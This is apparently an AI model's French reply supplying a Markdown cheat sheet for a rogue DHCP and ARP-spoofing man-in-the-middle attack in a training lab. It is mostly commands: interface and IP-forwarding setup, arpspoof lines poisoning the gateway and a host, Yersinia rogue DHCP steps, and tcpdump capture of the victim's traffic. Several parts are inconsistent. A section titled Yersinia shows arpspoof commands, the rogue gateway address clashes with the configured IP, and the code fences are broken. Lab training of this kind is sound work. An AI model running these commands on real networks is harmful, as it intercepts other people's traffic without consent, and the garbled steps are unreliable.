



Voici le code complet. Tu as juste à cliquer sur **"Copier"** en haut à droite du bloc noir ci-dessous, et à le coller directement dans ton fichier `.md` sur Git.

````markdown
# 🏴‍☠️ Cheat Sheet : Attaque Rogue DHCP & MITM (RED-01)

Configuration rapide pour la machine attaquante dans le labo `formation.lab`.

## 1. Configuration Réseau & Routage (One-Liner)
Copie tout ce bloc et colle-le dans le terminal de **RED-01** pour tout configurer d'un coup (IP + Passerelle + IP Forwarding).

```bash
# Reset de l'interface (au cas où)
sudo ip addr flush dev ens4
sudo ip route flush dev ens4

# Configuration IP et Route
sudo ip link set ens4 up
sudo ip addr add 10.1.0.100/24 dev ens4
sudo ip route add default via 10.1.0.254 dev ens4

echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Activation du mode Routeur (IP Forwarding)
echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

# Vérification
echo "----------------------------------------"
echo "IP Configurée :"
ip -4 a show ens4 | grep inet
echo "Route par défaut :"
ip route | grep default
echo "IP Forwarding (Doit être 1) :"
cat /proc/sys/net/ipv4/ip_forward
echo "----------------------------------------"
````

-----

## 2\. Lancer l'attaque (Yersinia)

Lance l'outil en mode interactif.

```bash
sudo arpspoof -i ens4 -t 10.1.0.254 10.1.0.1


sudo arpspoof -i ens4 -t 10.1.0.1 10.1.0.254
```

  * **F2** (Mode DHCP) -\> **x** (Attack menu) -\> **Rogue DHCP Server**
  * **Gateway :** `10.1.0.253` (L'IP du Rogue)
  * **DNS :** `8.8.8.8`

-----

## 3\. Espionnage (Tcpdump)

Une fois que la victime a mordu à l'hameçon (IP reçue en .101+), lance ça pour voir son trafic.

```bash
# Voir tout le trafic de la victime (remplacer l'IP)
sudo tcpdump -i ens4 -n host 10.1.0.101
```

**Filtres utiles :**

  * `port 80` : Voir seulement le web (HTTP).
  * `icmp` : Voir seulement les pings.
  * `-w capture.pcap` : Sauvegarder dans un fichier pour ouvrir avec Wireshark plus tard.

<!-- end list -->

```
```